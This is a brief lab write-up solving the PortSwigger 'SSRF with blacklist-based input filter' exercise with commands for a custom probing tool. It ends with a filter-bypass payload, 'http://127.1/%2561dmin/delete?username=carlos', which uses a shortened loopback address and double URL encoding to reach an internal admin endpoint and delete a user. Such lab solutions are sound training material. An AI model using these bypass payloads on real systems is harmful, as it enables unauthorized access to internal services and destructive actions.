# SSRF with blacklist-based input filter

https://portswigger.net/web-security/ssrf/lab-ssrf-with-blacklist-filter

## Exploit

1. Confirm the direct request is blocked (non-blind, no-defence fails):
   `python -m lib.ssrf.probe <lab-url> --path /product/stock --param stockApi --target http://localhost/admin`
2. Iterate the cheat sheet to find a pattern the filter lets through:
   `python -m lib.ssrf.bypass <lab-url> --path /product/stock --param stockApi --internal 127.0.0.1`
3. Read the body (not the status) for the winner, then fire it with the admin path; here `http://127.1/` passes and the filtered "admin" is double-URL-encoded (admin -> %2561dmin):
   `python -m lib.ssrf.probe <lab-url> --path /product/stock --param stockApi --target 'http://127.1/%2561dmin/delete?username=carlos'`
